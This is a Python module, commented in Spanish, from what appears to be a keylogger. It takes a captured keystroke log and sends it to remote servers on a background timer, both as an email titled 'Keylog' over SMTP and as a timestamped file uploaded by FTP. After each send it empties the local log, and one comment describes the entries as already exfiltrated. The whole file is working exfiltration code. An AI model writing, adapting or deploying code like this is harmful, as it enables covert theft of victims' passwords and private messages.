import os
import smtplib
import ftplib
import time
import threading
from datetime import datetime
from . import config


def enviar_por_correo():
    """Lee el log y lo envía por email via SMTP. Limpia el archivo tras el envío."""
    if not config.EMAIL_ENABLED:
        return
    try:
        with open(config.LOG_FILE, 'r') as f:
            contenido = f.read()
        # No enviar si el log está vacío para evitar correos en blanco
        if not contenido.strip():
            return

        asunto = f"Keylog - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        cuerpo = f"Hora: {datetime.now()}\n\n{contenido}"
        # Formato RFC 2822 mínimo para que el servidor SMTP lo acepte
        mensaje = (
            f"From: {config.EMAIL_ADDRESS}\n"
            f"To: {config.TO_EMAIL}\n"
            f"Subject: {asunto}\n\n{cuerpo}"
        )

        server = smtplib.SMTP(config.SMTP_SERVER, config.SMTP_PORT)
        # STARTTLS eleva la conexión a cifrada sin cambiar de puerto (587)
        server.starttls()
        server.login(config.EMAIL_ADDRESS, config.EMAIL_PASSWORD)
        server.sendmail(config.EMAIL_ADDRESS, config.TO_EMAIL, mensaje.encode('utf-8'))
        server.quit()
        # Vaciar el log tras el envío para no reenviar entradas ya exfiltradas
        open(config.LOG_FILE, 'w').close()
        print("[+] Correo enviado")
    except Exception as e:
        print(f"[!] Error al enviar correo: {e}")


def enviar_por_ftp():
    """Sube el log al servidor FTP con nombre único por timestamp. Limpia el archivo tras el envío."""
    if not config.FTP_ENABLED:
        return
    try:
        if not os.path.exists(config.LOG_FILE):
            return
        # Evitar subir archivos vacíos que ocuparían espacio sin utilidad
        if os.path.getsize(config.LOG_FILE) == 0:
            return

        ftp = ftplib.FTP()
        ftp.connect(config.FTP_SERVER, 21, timeout=30)
        ftp.login(config.FTP_USER, config.FTP_PASS)
        # Modo activo para compatibilidad con servidores FTP sin NAT transversal
        ftp.set_pasv(False)
        ftp.cwd(config.FTP_PATH)

        # Nombre único por timestamp para no sobreescribir logs anteriores
        nombre_remoto = f"log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(config.LOG_FILE, 'rb') as f:
            ftp.storbinary(f'STOR {nombre_remoto}', f)
        ftp.quit()
        # Vaciar el log local tras la subida exitosa
        open(config.LOG_FILE, 'w').close()
        print("[+] Archivo subido por FTP")
    except Exception as e:
        print(f"[!] Error FTP: {e}")


def _envio_periodico():
    """Bucle que cada SEND_INTERVAL segundos intenta enviar el log."""
    while True:
        time.sleep(config.SEND_INTERVAL)
        enviar_por_correo()
        enviar_por_ftp()


def iniciar_hilo_envio():
    """Lanza el hilo de envío periódico en segundo plano."""
    # daemon=True permite que el hilo muera automáticamente al cerrar el proceso principal
    hilo = threading.Thread(target=_envio_periodico, daemon=True)
    hilo.start()
    return hilo
